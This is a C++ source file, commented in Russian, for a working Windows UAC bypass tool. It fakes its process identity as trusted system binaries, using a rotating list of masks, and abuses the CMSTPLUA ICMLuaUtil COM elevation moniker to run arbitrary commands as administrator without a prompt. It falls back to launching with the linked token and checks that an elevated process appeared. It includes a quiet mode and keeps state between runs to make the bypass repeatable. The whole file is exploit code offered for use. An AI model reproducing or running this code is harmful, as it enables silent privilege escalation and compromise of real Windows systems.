// 05_auto — рабочий обход «из коробки»: ротация масок + проверка результата
//
// Это основной инструмент. Отличие от 01_icmlua:
//   * сам проверяет, что повышенный процесс действительно появился;
//   * если одна маска отказала (0x800704C7) — молча идёт к следующей;
//   * при провале ICMLuaUtil пробует связанный токен;
//   * умеет ждать окно и возвращать понятный код выхода:
//       0 — повышение удалось
//       1 — метод недоступен в этой сессии
//       2 — неверные аргументы
//
// Почему нужна ротация: AppInfo разрешает тихое повышение один раз на пару
// (имя образа из PEB + CLSID) в пределах сессии входа. Смена маски даёт новый
// «чистый» ключ, поэтому обход перестаёт быть одноразовым.
//
// Сборка: build.cmd
// Использование:
//   uacbypass.exe                          -> cmd.exe от админа
//   uacbypass.exe "whoami /groups"         -> команда, ждём появления HIGH cmd
//   uacbypass.exe --quiet "cmd /c ..."     -> без вывода, только код возврата
//   uacbypass.exe --exe notepad.exe        -> другой исполняемый файл

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <objbase.h>
#include <io.h>
#include <fcntl.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

static bool g_quiet = false;

#define SAY(...) do { if (!g_quiet) wprintf(__VA_ARGS__); } while (0)

static const wchar_t *kMasks[] = {
    L"C:\\Windows\\System32\\rundll32.exe",
    L"C:\\Windows\\System32\\mshta.exe",
    L"C:\\Windows\\System32\\dllhost.exe",
    L"C:\\Windows\\System32\\svchost.exe",
    L"C:\\Windows\\System32\\mmc.exe",
    L"C:\\Windows\\System32\\wusa.exe",
    L"C:\\Windows\\explorer.exe",
    L"C:\\Windows\\System32\\WerFault.exe",
    L"C:\\Windows\\System32\\msinfo32.exe",
    L"C:\\Windows\\System32\\computerdefaults.exe",
    L"C:\\Windows\\System32\\fodhelper.exe",
    L"C:\\Windows\\System32\\sdclt.exe",
    L"C:\\Windows\\System32\\cmstp.exe",
    L"C:\\Windows\\System32\\wscript.exe",
    L"C:\\Windows\\System32\\cscript.exe",
};
static const int kMaskCount = static_cast<int>(sizeof(kMasks) / sizeof(kMasks[0]));

static const GUID CLSID_CMSTPLUA =
{ 0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 } };
static const GUID IID_ICMLuaUtil =
{ 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

struct ICMLuaUtilVtbl
{
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(void *, REFIID, void **);
    ULONG(STDMETHODCALLTYPE *AddRef)(void *);
    ULONG(STDMETHODCALLTYPE *Release)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasCredentials)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasEntryProperties)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRasEntry)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSection)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSectionEx)(void *);
    HRESULT(STDMETHODCALLTYPE *CreateLayerDirectory)(void *);
    HRESULT(STDMETHODCALLTYPE *ShellExec)(void *, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG);
    HRESULT(STDMETHODCALLTYPE *SetRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegKeysWithoutSubKeys)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRegTree)(void *);
};

struct ICMLuaUtil { const ICMLuaUtilVtbl *lpVtbl; };

typedef struct _MY_US { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } MY_US;
typedef struct _MY_PP
{
    BYTE r1[16];
    PVOID r2[10];
    MY_US ImagePathName;
    MY_US CommandLine;
} MY_PP;
typedef struct _MY_PEB
{
    BYTE r1[2];
    BYTE BeingDebugged;
    BYTE r2[1];
    PVOID r3[2];
    PVOID Ldr;
    MY_PP *ProcessParameters;
} MY_PEB;

static bool masquerade(const std::wstring &fake)
{
#ifdef _WIN64
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readgsqword(0x60));
#else
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readfsdword(0x30));
#endif
    if (!peb || !peb->ProcessParameters) return false;
    MY_PP *pp = peb->ProcessParameters;
    const size_t n = fake.size();
    const size_t bytes = (n + 1) * sizeof(wchar_t);
    bool ok = true;
    auto set = [&](MY_US &us)
    {
        if (!us.Buffer || us.MaximumLength < bytes) { ok = false; return; }
        wmemcpy(us.Buffer, fake.c_str(), n);
        us.Buffer[n] = 0;
        us.Length = static_cast<USHORT>(n * sizeof(wchar_t));
    };
    set(pp->ImagePathName);
    set(pp->CommandLine);
    return ok;
}

static std::wstring stateDir()
{
    wchar_t buf[MAX_PATH] = { 0 };
    DWORD n = GetEnvironmentVariableW(L"LOCALAPPDATA", buf, MAX_PATH);
    std::wstring d = (n > 0 && n < MAX_PATH) ? buf : L"C:\\ProgramData";
    d += L"\\uacbypass";
    CreateDirectoryW(d.c_str(), nullptr);
    return d;
}

static int readIndex()
{
    std::wstring p = stateDir() + L"\\auto.idx";
    HANDLE h = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return 0;
    char b[32] = { 0 };
    DWORD got = 0;
    ReadFile(h, b, sizeof(b) - 1, &got, nullptr);
    CloseHandle(h);
    int v = atoi(b);
    return (v >= 0 && v < kMaskCount) ? v : 0;
}

static void writeIndex(int v)
{
    std::wstring p = stateDir() + L"\\auto.idx";
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    char b[32];
    int n = sprintf_s(b, "%d", v);
    DWORD w = 0;
    WriteFile(h, b, n, &w, nullptr);
    CloseHandle(h);
}

static bool findCmstpluaClsid(GUID &out)
{
    const wchar_t *roots[] = { L"Software\\Classes\\CLSID", L"Software\\Classes\\WOW6432Node\\CLSID" };
    for (int ri = 0; ri < 2; ++ri)
    {
        HKEY hk = nullptr;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, roots[ri], 0, KEY_READ, &hk) != ERROR_SUCCESS)
            continue;
        DWORD idx = 0;
        wchar_t name[128];
        for (;;)
        {
            DWORD nlen = 128;
            if (RegEnumKeyExW(hk, idx++, name, &nlen, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS)
                break;
            wchar_t sub[320], ips[512];
            swprintf_s(sub, L"%s\\%s\\InProcServer32", roots[ri], name);
            HKEY hIps = nullptr;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &hIps) != ERROR_SUCCESS)
                continue;
            DWORD sz = sizeof(ips), typ = 0;
            bool isCmstplua = RegQueryValueExW(hIps, L"", nullptr, &typ,
                                               (LPBYTE)ips, &sz) == ERROR_SUCCESS &&
                              typ == REG_EXPAND_SZ &&
                              _wcsicmp(ips, L"%SystemRoot%\\System32\\cmstplua.dll") == 0;
            bool elev = false;
            if (isCmstplua)
            {
                wchar_t ev[384];
                swprintf_s(ev, L"%s\\%s\\Elevation", roots[ri], name);
                HKEY hEv = nullptr;
                DWORD enabled = 0, esz = sizeof(enabled);
                elev = RegOpenKeyExW(HKEY_LOCAL_MACHINE, ev, 0, KEY_READ, &hEv) == ERROR_SUCCESS &&
                       RegQueryValueExW(hEv, L"Enabled", nullptr, nullptr,
                                        (LPBYTE)&enabled, &esz) == ERROR_SUCCESS &&
                       enabled == 1;
                if (hEv) RegCloseKey(hEv);
            }
            if (hIps) RegCloseKey(hIps);
            if (elev)
            {
                std::wstring g = name;
                if (g.size() >= 38 && g[0] == L'{' && g[37] == L'}')
                {
                    if (CLSIDFromString(g.c_str(), &out) == S_OK)
                    {
                        RegCloseKey(hk);
                        return true;
                    }
                }
            }
        }
        RegCloseKey(hk);
    }
    return false;
}

static bool pidIsElevated(DWORD pid)
{
    HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!hp) return false;
    HANDLE ht = nullptr;
    bool high = false;
    if (OpenProcessToken(hp, TOKEN_QUERY, &ht))
    {
        TOKEN_ELEVATION e{};
        DWORD sz = sizeof(e);
        high = GetTokenInformation(ht, TokenElevation, &e, sz, &sz) && e.TokenIsElevated;
        CloseHandle(ht);
    }
    CloseHandle(hp);
    return high;
}

// Появился ли новый повышенный процесс с указанным именем.
static bool waitHighChild(const std::wstring &exeName, DWORD ms)
{
    const ULONGLONG t0 = GetTickCount64();
    while (GetTickCount64() - t0 < ms)
    {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE)
        {
            PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe))
            {
                do
                {
                    if (_wcsicmp(pe.szExeFile, exeName.c_str()) != 0) continue;
                    if (pidIsElevated(pe.th32ProcessID))
                    {
                        CloseHandle(snap);
                        return true;
                    }
                } while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
        }
        Sleep(120);
    }
    return false;
}

static HRESULT tryIcmlua(const std::wstring &mask, const std::wstring &exe,
                         const std::wstring &params, DWORD show)
{
    if (!masquerade(mask)) return E_FAIL;

    GUID clsid{};
    if (!findCmstpluaClsid(clsid))
        clsid = CLSID_CMSTPLUA;

    wchar_t mon[192];
    swprintf_s(mon, L"Elevation:Administrator!new:{%08lX-%04hX-%04hX-%02X%02X-%02X%02X%02X%02X%02X%02X}",
               clsid.Data1, clsid.Data2, clsid.Data3,
               clsid.Data4[0], clsid.Data4[1], clsid.Data4[2], clsid.Data4[3],
               clsid.Data4[4], clsid.Data4[5], clsid.Data4[6], clsid.Data4[7]);

    BIND_OPTS3 bo{};
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    ICMLuaUtil *p = nullptr;
    HRESULT hr = CoGetObject(mon, &bo, IID_ICMLuaUtil, reinterpret_cast<void **>(&p));
    if (FAILED(hr)) return hr;
    if (!p) return E_POINTER;

    hr = p->lpVtbl->ShellExec(p, exe.c_str(), params.empty() ? nullptr : params.c_str(),
                              L"C:\\Windows\\System32", SEE_MASK_DEFAULT, show);
    p->lpVtbl->Release(p);
    return hr;
}

// Запасной путь: связанный полный токен.
static bool tryLinked(const std::wstring &cmdline, DWORD show)
{
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_DUPLICATE, &tok))
        return false;
    TOKEN_LINKED_TOKEN lt{};
    DWORD rl = 0;
    bool got = GetTokenInformation(tok, TokenLinkedToken, &lt, sizeof(lt), &rl) != FALSE;
    CloseHandle(tok);
    if (!got || !lt.LinkedToken) return false;

    HANDLE linked = lt.LinkedToken;
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = static_cast<WORD>(show);
    si.lpDesktop = const_cast<LPWSTR>(L"WinSta0\\Default");
    PROCESS_INFORMATION pi{};

    std::wstring cl = cmdline;
    std::vector<wchar_t> buf(cl.begin(), cl.end());
    buf.push_back(0);

    BOOL ok = CreateProcessWithTokenW(linked, LOGON_WITH_PROFILE, nullptr, buf.data(),
                                      CREATE_UNICODE_ENVIRONMENT | CREATE_NEW_CONSOLE,
                                      nullptr, L"C:\\Windows\\System32", &si, &pi);
    if (!ok)
        ok = CreateProcessAsUserW(linked, nullptr, buf.data(), nullptr, nullptr, FALSE,
                                  CREATE_UNICODE_ENVIRONMENT | CREATE_NEW_CONSOLE,
                                  nullptr, L"C:\\Windows\\System32", &si, &pi);
    CloseHandle(linked);
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    return ok == TRUE;
}

static void usage()
{
    wprintf(L"05_auto — рабочий обход UAC (ротация масок + проверка)\n\n");
    wprintf(L"  uacbypass.exe [--quiet] [--exe <файл>] [--no-wait] [команда]\n\n");
    wprintf(L"  Без аргументов: cmd.exe от админа.\n");
    wprintf(L"  --quiet     ничего не печатать, только код возврата\n");
    wprintf(L"  --exe X     запустить X вместо cmd.exe\n");
    wprintf(L"  --no-wait   не ждать появления повышенного процесса\n\n");
    wprintf(L"Коды возврата: 0 — успех, 1 — метод недоступен, 2 — аргументы.\n");
}

int wmain(int argc, wchar_t **argv)
{
    SetConsoleOutputCP(CP_UTF8);
    _setmode(_fileno(stdout), _O_U8TEXT);
    std::wstring payload;
    std::wstring exe = L"C:\\Windows\\System32\\cmd.exe";
    bool wait = true;
    bool gotCmd = false;

    for (int i = 1; i < argc; ++i)
    {
        std::wstring a = argv[i];
        if (a == L"--quiet" || a == L"-q") { g_quiet = true; continue; }
        if (a == L"--no-wait") { wait = false; continue; }
        if (a == L"--exe")
        {
            if (i + 1 >= argc) { wprintf(L"[-] --exe требует значение\n"); return 2; }
            exe = argv[++i];
            if (exe.find(L'\\') == std::wstring::npos)
                exe = L"C:\\Windows\\System32\\" + exe;
            continue;
        }
        if (a == L"--help" || a == L"-h" || a == L"/?") { usage(); return 0; }
        if (gotCmd) payload += L' ';
        payload += a;
        gotCmd = true;
    }

    HRESULT hrInit = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hrInit) && hrInit != RPC_E_CHANGED_MODE)
    {
        SAY(L"[-] CoInitializeEx 0x%08lX\n", hrInit);
        return 1;
    }

    // Имя процесса для проверки результата.
    std::wstring base = exe;
    size_t slash = base.find_last_of(L'\\');
    if (slash != std::wstring::npos) base = base.substr(slash + 1);

    const int start = readIndex();
    bool done = false;

    // 1) ICMLuaUtil с ротацией масок
    for (int t = 0; t < kMaskCount && !done; ++t)
    {
        const int idx = (start + t) % kMaskCount;
        SAY(L"[*] ICMLuaUtil, маска %d/%d: %ls\n", idx + 1, kMaskCount, kMasks[idx]);

        HRESULT hr = tryIcmlua(kMasks[idx], exe, payload, SW_SHOWNORMAL);
        SAY(L"    -> 0x%08lX\n", hr);

        if (SUCCEEDED(hr))
        {
            if (wait)
                done = waitHighChild(base, 5000);
            else
                done = true;

            if (done)
            {
                writeIndex((idx + 1) % kMaskCount);
                SAY(L"[+] повышение выполнено, маска %ls\n", kMasks[idx]);
            }
            else
            {
                SAY(L"[!] ShellExec вернул S_OK, но повышенный процесс не появился\n");
            }
        }
    }

    // 2) Запасной путь — связанный токен
    if (!done)
    {
        SAY(L"[*] ICMLuaUtil не дал результата, пробую связанный токен\n");
        std::wstring cl = L"cmd.exe /c " + payload;
        if (payload.empty())
            cl = exe;
        if (tryLinked(cl, SW_SHOWNORMAL))
        {
            if (!wait || waitHighChild(base, 5000))
            {
                done = true;
                SAY(L"[+] повышение выполнено через связанный токен\n");
            }
        }
        else
        {
            SAY(L"[-] связанный токен недоступен\n");
        }
    }

    if (hrInit == S_OK) CoUninitialize();

    if (done)
    {
        SAY(L"[+] OK\n");
        return 0;
    }
    SAY(L"[-] не удалось. Все маски в этой сессии входа отработаны.\n");
    SAY(L"    Выйди и войди снова (или перезагрузись) — кэш AppInfo очистится.\n");
    return 1;
}
